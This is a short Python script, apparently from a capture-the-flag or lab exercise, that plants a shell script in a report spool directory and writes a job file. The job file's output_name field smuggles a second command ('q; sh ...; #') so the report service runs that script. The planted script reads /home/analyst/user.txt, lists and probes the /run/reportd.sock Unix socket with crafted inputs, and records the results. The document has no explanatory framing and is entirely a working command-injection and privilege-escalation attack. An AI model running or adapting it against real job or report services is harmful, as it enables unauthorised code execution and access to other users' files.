import os
a = r'''#!/bin/sh
echo ==ID
id
echo ==USER
cat /home/analyst/user.txt 2>&1
echo ==SOCK
ls -la /run/reportd.sock 2>&1
echo ==PROBE
python3 - <<'PY'
import socket
for p in [b"hello\n", b"GET /tmp/z\n", b"/tmp/z AAA\n", b"1002 /tmp/z AAA\n"]:
    try:
        s=socket.socket(socket.AF_UNIX); s.settimeout(2); s.connect('/run/reportd.sock'); s.sendall(p)
        try: print(repr(p), '=>', repr(s.recv(4096)))
        except Exception as e: print(repr(p),'recv',e)
        s.close()
    except Exception as e: print(repr(p),'conn',e)
PY
'''
open('/var/spool/reportforge/a.sh','w').write(a)
open('/var/spool/reportforge/j.job','w').write("report_id: 1\noutput_name: q; sh /var/spool/reportforge/a.sh > /var/spool/reportforge/a.out 2>&1; #\n")
print("ready", os.path.getsize('/var/spool/reportforge/a.sh'))
